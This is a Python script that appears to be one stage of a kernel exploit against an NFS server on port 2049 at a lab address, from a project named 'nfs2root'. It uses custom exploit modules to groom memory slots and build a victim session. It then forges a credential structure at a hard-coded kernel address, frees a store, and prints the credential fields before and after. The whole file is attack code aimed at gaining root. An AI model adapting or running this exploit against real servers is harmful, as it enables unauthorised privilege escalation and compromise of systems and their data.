#!/usr/bin/env python3
import os,sys,struct
HOST="10.0.3.50"; PORT=2049
os.environ["TF_KC"]="1"; os.environ.setdefault("TF_QUIET","1")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, zf_exploit3 as Z, chain2 as C2
K=T.KCX
A=int(os.environ.get("FA","0xffff8af654f977c8"),0)
UB=202006
_o=Z.make_ident
def mk(index,tag=None,nslots=Z.SLOTS_PER_PAGE,ngids=Z.NGIDS):
    return Z.Ident(tag or "v%02d"%index,Z.GID_BASE0+Z.GID_STRIDE*index,nslots=nslots,ngids=ngids,uid_base=UB)
Z.make_ident=mk
ch=T._new_chain(); ch.fill96(why="kf")
sid=T.build_victim(ch,None,index=95)
offmap,blob,info=T.wire_map(ch,sid); ch.map_offsets(sid,offmap)
pairs=list(ch.pairs.get(sid,[])); w,t=pairs[0]
sl=K.sess(sid)
def slot(i): return Z.parse_slot_bytes(K.read(K.q(sl+176+8*i),C2.SLOT_SIZE))
def pg(): return K.page(A)
print("A=%#x before page=%s raw=%s"%(A,pg(),K.read(A,8).hex()),flush=True)
st1,q1,tr1=T.store_sweep(ch,sid,w,C2.build_forge(A),"ff",1)
r=slot(t)
print("forge store w=%d t=%d st=%s(W=%s) succ cred principal=%#x gi=%#x"%(w,t,st1,Z.status_name(st1),r["principal"],r["gi"]),flush=True)
st2,q2,tr2=T.store_sweep(ch,sid,t,b"","fk",0)
print("free store t st=%s(%s) tried=%s"%(st2,Z.status_name(st2),tr2[-3:]),flush=True)
print("A after: page=%s raw=%s"%(pg(),K.read(A,8).hex()),flush=True)
print("slot t now principal=%#x gi=%#x"%(slot(t)["principal"],slot(t)["gi"]),flush=True)
